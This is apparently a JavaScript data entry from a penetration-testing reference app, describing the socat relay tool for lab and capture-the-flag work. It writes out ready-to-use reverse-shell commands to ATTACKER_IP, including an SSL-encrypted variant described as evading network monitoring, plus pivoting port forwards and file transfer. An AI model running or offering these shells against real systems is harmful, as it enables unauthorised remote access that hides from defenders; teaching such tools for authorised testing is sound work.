// NullPath Tool — Socat (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'socat', name: 'Socat', category: ToolCategory.NETWORK_RECON, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: null, github: null,
  attackPhases: [AttackPhase.FOOTHOLD, AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Multipurpose relay tool — netcat on steroids with SSL and PTY support.',
    longDescription: 'Socat (SOcket CAT) establishes two bidirectional byte streams and transfers data between them. Think of it as an advanced netcat that supports SSL/TLS encryption, proper PTY allocation (interactive shells), and port forwarding. Essential when you need an encrypted reverse shell or a fully interactive TTY without the python pty.spawn hack.',
    keyCapabilities: [
      'Fully interactive TTY reverse shells', 'SSL/TLS encrypted connections', 'Port forwarding and relay',
      'File transfer', 'UDP support', 'Unix socket support', 'Proper signal handling',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install socat', notes: 'Pre-installed' }], verifyCommand: 'socat -V', requiredPrivileges: 'None (root for privileged ports)' },
  coreConcepts: [
    { name: 'Key Concepts', items: [
      { flag: 'TCP4-LISTEN:PORT', name: 'TCP Listener', description: 'Listen on a TCP port', difficulty: Difficulty.BEGINNER },
      { flag: 'TCP4:HOST:PORT', name: 'TCP Connect', description: 'Connect to a remote TCP port', difficulty: Difficulty.BEGINNER },
      { flag: 'EXEC', name: 'Execute', description: 'Execute a program: EXEC:/bin/bash', difficulty: Difficulty.BEGINNER },
      { flag: 'PTY', name: 'PTY Allocation', description: 'Allocate a proper pseudo-terminal', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'OPENSSL-LISTEN', name: 'SSL Listen', description: 'Listen with SSL/TLS encryption', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'OPENSSL', name: 'SSL Connect', description: 'Connect with SSL/TLS encryption', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'STDIN', name: 'Standard Input', description: 'Read from stdin', difficulty: Difficulty.BEGINNER },
      { flag: 'fork', name: 'Fork', description: 'Handle multiple connections', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'reuseaddr', name: 'Reuse Address', description: 'Allow port reuse', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'Fully Interactive Reverse Shell', command: '# Attacker (listener with TTY):\nsocat file:`tty`,raw,echo=0 TCP-LISTEN:4444\n\n# Target:\nsocat exec:\'bash -li\',pty,stderr,setsid,sigint,sane TCP:ATTACKER_IP:4444', explanation: 'Creates a fully interactive shell with proper TTY — tab completion, arrow keys, Ctrl+C all work. No python pty.spawn hack needed.', nextStep: 'This is the cleanest reverse shell. Use this over nc when socat is available on target.' },
    { title: 'Simple Reverse Shell (like nc)', command: '# Attacker:\nsocat TCP-LISTEN:4444 -\n\n# Target:\nsocat TCP:ATTACKER_IP:4444 EXEC:/bin/bash', explanation: 'Basic reverse shell like netcat, but with more reliable connections.' },
    { title: 'Port Forward', command: 'socat TCP-LISTEN:8080,fork TCP:INTERNAL_HOST:80', explanation: 'Forward local port 8080 to an internal host port 80. Useful for pivoting.' },
  ],
  intermediateUsage: [
    { title: 'Encrypted Reverse Shell (SSL)', command: '# Generate cert:\nopenssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 1000 -out shell.crt\ncat shell.key shell.crt > shell.pem\n\n# Attacker:\nsocat OPENSSL-LISTEN:4443,cert=shell.pem,verify=0 file:`tty`,raw,echo=0\n\n# Target:\nsocat OPENSSL:ATTACKER_IP:4443,verify=0 EXEC:\'bash -li\',pty,stderr,setsid,sigint,sane', explanation: 'SSL-encrypted interactive shell. Traffic is encrypted — evades network monitoring.', caveats: ['Need to generate SSL cert first', 'socat must be on target'] },
    { title: 'File Transfer', command: '# Receiver:\nsocat TCP-LISTEN:9001 FILE:received_file,create\n\n# Sender:\nsocat TCP:RECEIVER_IP:9001 FILE:file_to_send', explanation: 'Transfer files through socat.' },
  ],
  commonMistakes: [
    { mistake: 'Using nc when socat is available', why: 'nc gives a dumb shell. socat gives a fully interactive TTY.', fix: 'Always check: which socat. If available, use socat for the shell.' },
    { mistake: 'Forgetting pty,stderr,setsid,sigint,sane options', why: 'Without these, the shell is still dumb (no tab completion, no arrow keys).', fix: 'Full magic string: EXEC:\'bash -li\',pty,stderr,setsid,sigint,sane' },
  ],
  seeAlso: { tools: ['netcat', 'chisel', 'pwncat-cs', 'ssh-tunneling'], technologies: [], externalLinks: [] },
};
